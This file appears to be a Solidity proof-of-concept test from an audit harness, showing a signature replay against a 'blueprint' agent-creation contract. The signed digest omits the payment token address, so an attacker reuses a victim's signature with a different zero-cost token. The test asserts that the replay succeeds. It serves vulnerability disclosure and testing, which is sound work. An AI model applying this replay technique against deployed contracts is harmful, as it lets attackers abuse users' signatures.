// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L01_r1 is ExhibitHarness {
    MockERC20 internal token2;
    address internal victim;
    uint256 internal constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(VICTIM_PK);
        token2 = new MockERC20();

        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(token2));

        // admin setup: enable two payment tokens
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(token2), 0);

        // victim funds and approves the intended payment token
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory prop = "proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // victim's original transaction (consumes projectId)
        vm.prank(victim);
        blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(mockToken), sig);

        // attacker replays the same signature with a different tokenAddress
        address attacker = address(0xBEEF);
        _attacker(attacker);

        vm.prank(attacker);
        bool ok;
        try blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(token2), sig) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "replay did not succeed");
    }
}
